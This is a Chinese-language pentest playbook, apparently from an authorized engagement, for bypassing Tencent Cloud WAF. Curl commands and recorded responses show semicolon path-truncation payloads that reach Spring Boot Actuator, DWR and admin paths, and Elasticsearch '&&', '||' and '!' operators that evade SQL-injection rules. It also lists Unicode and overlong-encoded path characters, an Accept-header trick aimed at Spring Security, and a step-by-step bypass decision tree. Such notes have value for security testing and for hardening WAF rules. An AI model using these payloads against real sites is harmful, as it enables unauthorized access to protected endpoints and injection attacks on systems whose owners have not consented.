# 腾讯云 WAF 绕过技术

实战总结（2026-08 授权渗透测试验证）。腾讯云 WAF 的核心弱点是**基于路径模式匹配**，对路径中的特殊字符（分号、Unicode 字符）处理与 nginx/Spring Boot 不一致。

## WAF 指纹确认

```
Server: stgw                          # 腾讯云 STGW 网关
Server: nginx                         # 或仅显示 nginx
拦截页面特征：
  - 403 + 146 字节（nginx 标准 403）
  - 403 + 2757 字节（腾讯云 WAF 拦截页，含 "您的请求可能包含攻击信息" 或 "您的请求已中断"）
  - 拦截页引用 domain-config-1256704386.cos.accelerate.myqcloud.com
  - 含请求 UUID 和 "提交反馈" 按钮
  - 引用 api.waf.qq.com/waf-attack-feedback/
```

## 核心绕过 1：分号截断 `/;`（最高价值）

**原理**：腾讯云 WAF 对路径做精确字符串匹配（如拦截 `/actuator/`），但 nginx 会将 `/;xxx` 中的分号及前缀视为路径参数（matrix parameter），规范化后传递给后端。WAF 看到的是 `/;actuator/`（不匹配拦截规则），后端收到的是 `/actuator/`。

### 绕过模式

```
原始路径          WAF 拦截     分号绕过            后端收到
/actuator/env     403         /;actuator/env      /actuator/env（到达 Spring Boot）
/dwr/engine.js    403         /dwr;/engine.js     /dwr/engine.js（到达 DWR Servlet）
/admin/           403         /;admin/            /admin/（到达后端路由）
```

### 实战验证（Spring Boot Actuator）

```bash
# WAF 拦截
curl -s -o /dev/null -w "%{http_code}" "https://TARGET/actuator/health"
# → 403

# 分号绕过 → 到达 Spring Boot Actuator
curl -s "https://TARGET/;actuator/health"
# → 200 {"status":"UP"}

curl -s -o /dev/null -w "%{http_code}" "https://TARGET/;actuator/env"
# → 401（到达 Spring Security，认证保护）

# DWR 框架绕过
curl -s "https://TARGET/dwr;/engine.js" | head -1
# → 200（DWR 2.x engine.js，47KB）
```

### 分号截断变体

```
/;actuator/env          # 基本分号前缀
/;;actuator/env         # 双分号（也绕过 WAF，到达后端 401）
/;a;ctuator/env         # 分号插入关键字中间（也绕过）
/;actuator//env         # 双斜杠（绕过，到达 401）
/;actuator/./env        # 点号（绕过，到达 401）
/;actuator/env;bypass=1 # 分号后缀（绕过，到达 401）
/;x/../;actuator/env    # 路径穿越组合（绕过，到达 401）
```

### 适用场景

- Spring Boot Actuator 端点（`/actuator/*` 被 WAF 拦截）
- DWR 框架端点（`/dwr/*` 被 WAF 拦截）
- nginx location 限制的路径（`/admin/*` 被 nginx 403）
- 任何基于路径精确匹配的 WAF 规则

### 注意事项

- 分号绕过只绕过 WAF/nginx 的路径匹配，**不绕过应用层认证**（如 Spring Security 401）
- 如果后端有全局异常处理器（`@ControllerAdvice`），可能拦截非标准请求并返回统一错误
- `/%3B`（分号 URL 编码）绕过 WAF 但 nginx 不将其解码为分号，请求到达后端变成未知路径（catch-all 404）

## 核心绕过 2：ES/NoSQL 关键字替代

**原理**：腾讯云 WAF 的 SQL 注入规则检测 `AND`/`OR`/`NOT` 等 SQL 关键字，但不检测 ES（Elasticsearch）的符号替代语法 `&&`/`||`/`!`。当后端使用 ES query string 时，符号替代语法与关键字语法完全等价。

### 绕过对照表

```
WAF 拦截的 SQL 关键字        ES 符号替代（WAF 不拦截）
AND                          &&
OR                           ||
NOT                          !
```

### 实战验证（Elasticsearch query string 注入）

```bash
# WAF 拦截 AND
curl -s "https://TARGET/api/search?query=PCR' AND 1=1--"
# → "您的请求可能包含攻击信息，已被拦截"

# && 绕过 WAF（ES 语法等价于 AND）
curl -s "https://TARGET/api/search?query=PCR%20%26%26%20title:PCR"
# → 200，返回 733 条结果（字段查询生效）

# || 绕过 WAF（ES 语法等价于 OR）
curl -s "https://TARGET/api/search?query=PCR%20%7C%7C%20DNA"
# → 200，返回 806 条结果

# ! 绕过 WAF（ES 语法等价于 NOT）
curl -s "https://TARGET/api/search?query=PCR%20%26%26%20%21DNA"
# → 200，返回 759 条结果
```

### 被拦截 vs 不被拦截的 ES 语法

```
被 WAF 拦截：
  AND、OR、NOT（SQL 关键字）
  /**/（内联注释）
  AnD（大小写混合）
  %0aAND%0a（换行符+AND）
  双重 URL 编码的 AND

不被 WAF 拦截：
  &&、||、!（符号替代）
  PCR~（模糊搜索）
  PCR*（前缀搜索）
  title:PCR（字段查询）
  experimentId:[0 TO 9999]（范围查询）
  (PCR OR DNA) AND (RNA OR protein)（括号+AND+OR 组合，因为不含 1=1 模式）
  * AND _exists_:title（AND 不带 SQL 数字比较时不拦截）
```

### 关键发现：WAF 检测的是 SQL 模式而非 ES 关键字

```
* AND 1=1        → 拦截（匹配 SQL 注入模式）
* AND _exists_:x → 不拦截（不含 SQL 数字比较）
PCR AND PCR      → 不拦截（不含引号和数字比较）
PCR' AND 1=1--   → 拦截（完整 SQL 注入模式）
```

## 核心绕过 3：Unicode 字符绕过路径匹配

**原理**：WAF 对路径中的 Unicode 字符不做规范化，而 nginx/Tomcat 可能将其解码为不同字符。绕过 WAF 的路径匹配，但后端可能不识别该路径。

### 可绕过 WAF 的 Unicode 字符

```
%EF%BC%9B    全角分号 ；（绕过 WAF）
%C2%85       NEL 换行符（绕过 WAF）
%C2%A0       NBSP 不间断空格（绕过 WAF）
%E2%80%8E    LRM 从左到右标记（绕过 WAF）
%E2%80%8F    RLM 从右到左标记（绕过 WAF）
%E2%80%A9    段落分隔符（绕过 WAF）
%E2%80%A6    省略号 …（绕过 WAF）
%C0%3B       过长编码的分号（绕过 WAF）
%C0%BB       过长编码的 ;（绕过 WAF）
```

### 注意事项

- Unicode 字符绕过 WAF 后，nginx 通常不将其识别为路径分隔符，请求到达后端变成**未知路径**被 catch-all 路由处理（返回 404 或 SPA index.html）
- 实际利用价值有限——绕过了 WAF 但无法到达目标端点
- 适用于后端有自定义 URL 解析逻辑的场景

## 核心绕过 4：Accept 头变体

**原理**：Spring Security 的安全过滤器可能对不同 Accept 头走不同的处理路径。某些 Accept 值可能绕过安全过滤器的认证检查。

```bash
# 标准 Accept → 401（Spring Security 拦截）
curl -s -H "Accept: application/json" "https://TARGET/;actuator/env"
# → 401

# Spring Boot Actuator v2 Accept → 200（绕过 Spring Security 认证检查）
curl -s -H "Accept: application/vnd.spring-boot.actuator.v2+json" "https://TARGET/;actuator/env"
# → 200（但被 @ControllerAdvice 异常处理器拦截，返回 500）
```

### 注意事项

- Accept 头绕过 Spring Security 后，如果后端有 `@ControllerAdvice` 全局异常处理器，仍会拦截 actuator 响应
- 这是一个**部分绕过**——绕过了认证层但被异常处理层拦截
- 在没有全局异常处理器的 Spring Boot 应用上可能完全生效

## 无法绕过的防护

| 防护层 | 尝试过的绕过 | 结果 |
|--------|------------|------|
| Spring Security 401 | POST/PUT/DELETE 方法 | 200 但被异常处理器拦截 |
| Spring Security 401 | X-Forwarded-For: 127.0.0.1 | 401（未绕过） |
| Spring Security 401 | Authorization: Basic admin:admin | 401 |
| Spring Security 401 | X-Original-URL / X-Rewrite-URL | 无效 |
| @ControllerAdvice | 所有方法 | 统一返回错误 JSON |
| 极验 v4 验证码 | — | 未找到绕过方法 |

## 绕过决策树（腾讯云 WAF 专用）

```
请求被腾讯云 WAF 拦截（403 + "您的请求可能包含攻击信息"）
│
├── 路径被拦截（/actuator/、/admin/、/dwr/ 等）
│   ├── 1. 分号截断 /;path → 绕过 WAF 到达后端
│   │   └── 后端有认证？→ 尝试 Accept 头变体 / 方法切换
│   └── 2. Unicode 字符 %EF%BC%9B → 绕过 WAF 但可能到 catch-all 404
│
├── SQL 关键字被拦截（AND/OR/NOT）
│   ├── 1. && / || / ! 替代（ES/NoSQL 场景）
│   ├── 2. 去掉 SQL 数字比较（AND _exists_:field 不被拦截）
│   └── 3. 括号组合（(A OR B) AND (C OR D) 不被拦截）
│
├── 模板语法被拦截（{{}}/${}/#{}）
│   └── 目前未找到有效绕过（WAF 对模板语法拦截严格）
│
└── 注释被拦截（/**/）
    └── 目前未找到有效绕过
```
